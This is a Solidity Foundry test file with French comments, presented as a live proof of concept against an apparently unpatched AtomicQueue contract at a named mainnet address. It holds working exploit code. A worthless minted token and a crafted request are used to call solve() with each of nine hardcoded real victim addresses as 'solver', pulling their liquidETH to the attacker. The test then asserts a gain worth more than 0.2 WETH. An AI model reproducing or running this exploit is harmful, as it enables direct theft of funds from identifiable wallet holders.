// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

/// @dev interfaces minimales
interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IAtomicQueue {
    struct AtomicRequest {
        uint64 deadline;
        uint88 atomicPrice;
        uint96 offerAmount;
        bool inSolve;
    }

    function updateAtomicRequest(IERC20Like offer, IERC20Like want, AtomicRequest calldata userRequest) external;
    function solve(IERC20Like offer, IERC20Like want, address[] calldata users, bytes calldata runData, address solver)
        external;
}

interface IAccountantLike {
    function getRateInQuoteSafe(address quote) external view returns (uint256);
}

/// @dev token sans valeur que l'attaquant se mint à lui-même (c'est tout ce que les "victimes" reçoivent)
contract FakeOfferToken {
    string public constant name = "Fake";
    string public constant symbol = "FAKE";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(uint256 supply) {
        balanceOf[msg.sender] = supply;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }
}

/// @title PoC live — AtomicQueue.solve() sans contrôle d'accès sur `solver`
/// @notice Reproduit sur fork l'état actuel (décembre 2026) : l'AtomicQueue d'ether.fi Liquid
///         (0xD45884B592E316eB816199615A95C182F75dea07) n'a jamais été patchée (`runtime exact_match`
///         sur Sourcify, pas de pause/admin). Toute adresse ayant (solde + allowance active) vers la queue
///         peut être désignée comme `solver` et son solde "want" est tiré vers l'attaquant via la formule
///         assetsToUser = atomicPrice * offerAmount / 10**offerDecimals.
contract AtomicQueueLivePoC is Test {
    IAtomicQueue constant QUEUE = IAtomicQueue(0xD45884B592E316eB816199615A95C182F75dea07);
    IERC20Like constant LIQUID_ETH = IERC20Like(0xf0bb20865277aBd641a307eCe5Ee04E79073416C);
    IAccountantLike constant ACCOUNTANT = IAccountantLike(0x0d05D94a5F1E76C18fbeB7A13d17C8a314088198);
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    FakeOfferToken offer;

    function setUp() public {
        offer = new FakeOfferToken(1000e18);
        offer.approve(address(QUEUE), type(uint256).max);
    }

    // Adresses réelles (celles de l'exploit de sept. 2026, DeFiHackLabs) qui conservent encore
    // solde + allowance active vers AtomicQueue — vérifié dynamiquement à l'exécution.
    function _victims() internal pure returns (address[] memory v) {
        v = new address[](9);
        v[0] = 0x69da29127BC31909c26080105B585345DDe847D4;
        v[1] = 0x1226C76300A2a611182c08614B260c88bd6DB3B1;
        v[2] = 0xeE8D39AB46C685889B3E4A31347deDB5739D553D;
        v[3] = 0x0EACbaA94AEcc4e51d299a99915F64EE96F3b468;
        v[4] = 0x13B90df23158808185B247aB61EDe61b75d49E23;
        v[5] = 0x0ec7E8C2DDdEC157589208D19feF4927607CCfD1;
        v[6] = 0x516E726f53576Ee00Db9B96291CDD0F7EB5F8Cc7;
        v[7] = 0x4D4Ef453CF782926825F5768499C7e02DaA3A9E7;
        v[8] = 0x2cFb075E8FC0D99837653629B0A3d527f0769a1A;
    }

    function testLiveDrain() public {
        address[] memory victims = _victims();
        uint256 exploited;

        for (uint256 i; i < victims.length; ++i) {
            address v = victims[i];
            uint256 pullable = _min(LIQUID_ETH.balanceOf(v), LIQUID_ETH.allowance(v, address(QUEUE)));
            if (pullable == 0) continue;
            if (pullable > type(uint88).max) pullable = type(uint88).max;

            // Le "user" attaquant met une requête : offre 1e18 de FAKE (sans valeur), prix = pullable.
            // -> assetsToUser = atomicPrice * offerAmount / 1e18 = pullable (liquidETH).
            IAtomicQueue.AtomicRequest memory req = IAtomicQueue.AtomicRequest({
                deadline: type(uint64).max,
                atomicPrice: uint88(pullable),
                offerAmount: 1e18,
                inSolve: false
            });
            QUEUE.updateAtomicRequest(IERC20Like(address(offer)), LIQUID_ETH, req);

            // solver = la victime : la queue appelle finishSolve sur elle (fallback no-op),
            // puis veut.safeTransferFrom(victime -> attaquant, assetsToUser) avec son allowance.
            address[] memory users = new address[](1);
            users[0] = address(this);
            QUEUE.solve(IERC20Like(address(offer)), LIQUID_ETH, users, "", v);

            exploited++;
        }

        uint256 gained = LIQUID_ETH.balanceOf(address(this));
        uint256 rate = ACCOUNTANT.getRateInQuoteSafe(WETH); // liquidETH -> WETH (18 dec)
        uint256 wethValue = (gained * rate) / 1e18;

        emit log_named_uint("victimes exploitees", exploited);
        emit log_named_decimal_uint("liquidETH gagne", gained, 18);
        emit log_named_decimal_uint("valeur en WETH", wethValue, 18);

        assertGt(exploited, 0, "aucune victime exploitable");
        assertGt(gained, 0.2e18, "gain liquidETH attendu > 0.2");
        assertGt(wethValue, 0.2 ether, "valeur WETH attendue > 0.2");
    }

    function _min(uint256 a, uint256 b) internal pure returns (uint256) {
        return a < b ? a : b;
    }

    receive() external payable {}
}
